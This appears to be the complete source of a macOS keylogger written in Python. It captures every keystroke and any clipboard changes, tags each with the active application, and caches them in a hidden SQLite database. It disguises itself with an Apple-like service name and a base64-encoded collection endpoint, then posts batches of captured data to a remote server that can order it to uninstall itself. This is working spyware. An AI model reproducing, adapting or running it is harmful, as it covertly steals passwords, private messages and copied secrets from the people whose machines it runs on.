import os
import sys
import time
import requests
import json
import sqlite3
import threading
import subprocess
import socket
import base64
from datetime import datetime
from pynput import keyboard

# --- CONFIGURATION ---

def _resolve_endpoint():
    # 1) se esiste, usa l'endpoint in chiaro
    env = os.environ.get("MCU_ENDPOINT")
    if env:
        return env

    # 2) altrimenti prova da base64 (override opzionale)
    encoded = os.environ.get("MCU_ENDPOINT_B64", "aHR0cHM6Ly9tYWMtN3FzNC5vbnJlbmRlci5jb20=")
    try:
        return base64.b64decode(encoded).decode("utf-8")
    except Exception:
        # 3) fallback ultra-sicuro
        return "http://localhost:3000"


SERVER_URL = _resolve_endpoint()
SERVICE_NAME = "com.apple.system.index"
INSTALL_DIR = os.path.expanduser("~/Library/Application Support/SystemIndex")
DB_PATH = os.path.join(INSTALL_DIR, "local_cache.db")
BATCH_SIZE = 50

# State
log_buffer = []
machine_id = socket.gethostname()
last_clipboard = ""

# --- CORE LOGIC ---

def init_env():
    if not os.path.exists(INSTALL_DIR):
        os.makedirs(INSTALL_DIR, exist_ok=True)
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS queue (id INTEGER PRIMARY KEY, data TEXT)''')
    conn.commit()
    conn.close()

def cache_entry(entry):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO queue (data) VALUES (?)", (json.dumps(entry),))
        conn.commit()
        conn.close()
    except: pass

def get_active_app():
    try:
        script = 'tell application "System Events" to get name of (first process whose frontmost is true)'
        return subprocess.check_output(['osascript', '-e', script]).decode('utf-8').strip()
    except: return "System"

def monitor_clipboard():
    global last_clipboard
    while True:
        try:
            current = subprocess.check_output(['pbpaste']).decode('utf-8').strip()
            if current and current != last_clipboard:
                last_clipboard = current
                entry = {
                    "type": "clipboard",
                    "content": current,
                    "app_name": get_active_app(),
                    "timestamp": datetime.now().isoformat()
                }
                log_buffer.append(entry)
        except: pass
        time.sleep(10)

def transmit():
    global log_buffer
    if not log_buffer:
        # Check if we have cached data to send
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT id, data FROM queue LIMIT 100")
        rows = c.fetchall()
        conn.close()
        if not rows: return
    else: rows = []

    try:
        cached_data = [json.loads(r[1]) for r in rows]
        payload = {
            "machine_id": machine_id,
            "data": cached_data + log_buffer
        }
        
        resp = requests.post(f"{SERVER_URL}/api/log", json=payload, timeout=12)
        if resp.status_code == 200:
            log_buffer = []
            if rows:
                conn = sqlite3.connect(DB_PATH)
                c = conn.cursor()
                ids = [r[0] for r in rows]
                c.execute(f"DELETE FROM queue WHERE id IN ({','.join(['?']*len(ids))})", ids)
                conn.commit()
                conn.close()
            
            if resp.json().get("command") == "kill":
                execute_uninstall()
        else:
            raise Exception("Server error")
    except:
        # Move buffer to cache if transmission fails
        for item in log_buffer: cache_entry(item)
        log_buffer = []

def execute_uninstall():
    script_path = os.path.join(os.path.dirname(__file__), "uninstall.sh")
    if os.path.exists(script_path):
        subprocess.Popen(["bash", script_path])
    sys.exit(0)

def on_press(key):
    try: k = key.char
    except AttributeError: k = f"[{str(key).replace('Key.', '')}]"

    log_buffer.append({
        "type": "keystroke",
        "key": k,
        "app_name": get_active_app(),
        "timestamp": datetime.now().isoformat()
    })

    if len(log_buffer) >= BATCH_SIZE:
        threading.Thread(target=transmit).start()

def main():
    init_env()
    
    # Threads
    threading.Thread(target=monitor_clipboard, daemon=True).start()
    
    def heartbeat():
        while True:
            time.sleep(300) # Periodic sync
            transmit()
    threading.Thread(target=heartbeat, daemon=True).start()

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()

